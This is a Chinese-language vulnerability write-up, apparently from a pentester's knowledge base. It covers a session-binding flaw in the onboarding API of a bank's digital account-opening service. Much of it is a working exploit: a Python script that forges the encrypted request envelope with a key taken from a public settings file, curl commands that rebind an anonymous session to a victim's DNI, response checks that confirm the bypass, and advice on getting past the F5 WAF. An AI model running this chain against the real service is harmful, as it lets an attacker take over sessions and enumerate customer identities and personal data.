# hacetecliente onboarding：匿名会话被强制绑定到任意客户的 id_persona

实测目标：`https://<HOST>/onboarding/api/v1.0/`（数字开户 onboarding SPA，前置 F5 BIG-IP ASM）

## 0. 漏洞本质

- 服务端对部分业务接口确实做**会话归属校验**：判据是
  「该 session-id 绑定的 id_persona == 请求路径里的 id」。
  用错人访问会得到 `La persona no corresponde a la sesión indicada`。
- 但这个绑定关系可以**由匿名者任意改写**：
  `POST /onboarding/api/v1.0/consulta-oferta?canal=autogestion&deal=9999`
  会按请求体里的 DNI 解析出 `id_persona`，
  即使业务层随后返回 **409「No tiene cuentas para activar.」**、
  响应里既没有 `id_session` 也没有 `Set-Cookie`，
  **该 session-id 已经被登记并绑定到那个 id_persona**。
- 于是：只要知道受害人 DNI（8 位）→ 拿到其 id_persona → 用自己会话投一次 →
  之后所有「session persona == 路径 id」的一级校验对受害人一律放行。

一句话：归属校验存在，但归属关系本身没有认证，可被匿名伪造。

> 与 kb `hacetecliente-onboarding-personas-idor-session-mint-pii-enum` 的区别：
> 那条是 `/personas/{id}` **完全没有归属校验**；
> 本条是**有归属校验的接口**（`/biometria/{id}/documentos/sufa`），
> 但归属关系可被 409 拒绝分支静默改写。两条缺陷面不同、修法不同。

## 1. 前置条件

- 目标公网可达，无需任何账号 / Cookie / token。
- 匿名可读 `/onboarding/assets/environment-specific-settings/settings.json`，从中取 `leds`。
- 信封格式 = `IV 的 32 位 hex` + `base64(AES-256-CBC-PKCS7(key, 明文))`，`key = SHA-256(leds)`。
- 已知一个真实客户的 8 位 DNI；其 `id_persona` 可由其他越权/枚举面获取。
- 发请求只用 `curl`（F5 会按 TLS 指纹重置 python/urllib），全程 `--noproxy '*'`，限速 ≥2s。
- `python3 + cryptography` 仅用于本地加解密。

## 2. 构造信封（本地）

```python
# enc.py 用法: python3 enc.py "<leds>" "<明文>"
import hashlib, base64, os, sys
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding

PASS = sys.argv[1]
def enc(v):
    key = hashlib.sha256(PASS.encode()).digest()
    iv = os.urandom(16)
    p = padding.PKCS7(128).padder()
    d = p.update(v.encode()) + p.finalize()
    e = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    return iv.hex() + base64.b64encode(e.update(d) + e.finalize()).decode()

print(enc(sys.argv[2]))
```

解密响应时同理：前 32 个字符是 IV 的 hex，其余 base64 解码后 AES-CBC 解。

## 3. 第一步：建立自己的会话

```bash
SID_A=$(python3 -c 'import uuid;print(uuid.uuid4())')
curl -sS --noproxy '*' -i -X POST \
  "https://<HOST>/onboarding/api/v1.0/consulta-oferta?canal=autogestion&deal=9999" \
  -H 'Content-Type: application/json' \
  -H "session-id: $SID_A" \
  --data-binary "{\"numero_documento\":\"$(python3 enc.py "$LEDS" '31999001')\",\"email\":\"$(python3 enc.py "$LEDS" 'zz@example.com')\",\"telefono\":{\"numero\":\"$(python3 enc.py "$LEDS" '1100000067')\"}}"
```

期望 `HTTP 200`，业务体含 `id_session`，枚举后 `id_persona` 是本次 lead 自己的 id。
用这个会话访问自己的 `sufa`，应得
`La consulta de documentos SUFA no corresponde a la sesión indicada`（说明 persona 校验通过、第二道业务门拦截）。

## 4. 第二步：用受害人 DNI 覆盖会话归属（核心）

```bash
SID_B=$(python3 -c 'import uuid;print(uuid.uuid4())')
curl -sS --noproxy '*' -i -X POST \
  "https://<HOST>/onboarding/api/v1.0/consulta-oferta?canal=autogestion&deal=9999" \
  -H 'Content-Type: application/json' \
  -H "session-id: $SID_B" \
  --data-binary "{\"numero_documento\":\"$(python3 enc.py "$LEDS" '<VICTIM_DNI>')\",\"email\":\"$(python3 enc.py "$LEDS" 'zz@example.com')\",\"telefono\":{\"numero\":\"$(python3 enc.py "$LEDS" '1100000067')\"}}"
```

实测回显（HTTP 409 / 约 312B，无 `id_session`、无 `Set-Cookie`）：

```json
{"estado":"Conflict","codigo":409,
 "detalle":"Rechazo de onboarding para la persona '<VICTIM_ID_PERSONA>' en el flujo 'VALIDACION_TIPO_CLIENTE' debido a que 'No tiene cuentas para activar.'"}
```

**409 不等于失败**：会话已经绑定到 `<VICTIM_ID_PERSONA>`。

## 5. 第三步：两级文案差分（判定成立的关键）

```bash
# A) 目标 = 受害人 id  → 期望「SUFA 不对应」= 第一级已过
curl -sS --noproxy '*' -i -H "session-id: $SID_B" -H "X-Id-Persona: <VICTIM_ID_PERSONA>" \
  "https://<HOST>/onboarding/api/v1.0/biometria/<VICTIM_ID_PERSONA>/documentos/sufa"

# B) 阴性对照：目标 = 无关 id → 期望「La persona no corresponde」= 第一级失败
curl -sS --noproxy '*' -i -H "session-id: $SID_B" -H "X-Id-Persona: <OTHER_ID_PERSONA>" \
  "https://<HOST>/onboarding/api/v1.0/biometria/<OTHER_ID_PERSONA>/documentos/sufa"
```

实测（`<HOST>` = 数字开户主机）：

| 请求 | 状态/长度 | 文案 |
|---|---|---|
| biometria/<VICTIM> + session-id=SID_B | 400 / 242B | `La consulta de documentos SUFA no corresponde a la sesión indicada` → 第一级 persona 校验**通过** |
| biometria/<OTHER> + session-id=SID_B | 400 / 222B | `La persona no corresponde a la sesión indicada` → 第一级**失败** |

两条文案不同 ⇒ 会话的 persona 已经等于受害人。
换第二个全新 UUID（SID_C）从第 4 步重来，两级差异 2/2 稳定复现。

## 6. 真假分叉与边界

| 现象 | 判读 |
|---|---|
| 同一 session-id 对两个 id 返回**相同**文案 | 绑定未发生 → 证伪，停止 |
| 409 响应里没有 `id_session` / `Set-Cookie` | 正常；绑定是靠请求头里的 session-id，不靠返回值 |
| 把 `id_session`（数字）当 session-id 用 | 500 `No se encontró sesión para el token indicado`（4/4），session-id 只认客户端自造并在服务端登记过的 token |
| 9819B `text/html`「Solicitud Rechazada」 | F5 ASM 按 URL×方法拦截，不是"接口不存在" |
| 过了第一级 persona 校验，但仍是 400/业务拒绝 | 第二道业务门（本例 Super Familia 邀请状态）未满足；**不能据此报数据泄露** |

## 7. 影响

- 匿名者可把任意真实客户设为「自己会话的归属人」，为所有以
  「session persona == 路径 id」为唯一归属判据的接口打开第一道门。
- 本例该接口的最终数据出口还有第二道业务门，故本轮未读到新 PII；
  但该缺陷把「需要受害人身份态」的接口降级为「只需知道 DNI」，
  与 `<HOST>` 上其它匿名 DNI→id_persona 面组合后风险会放大。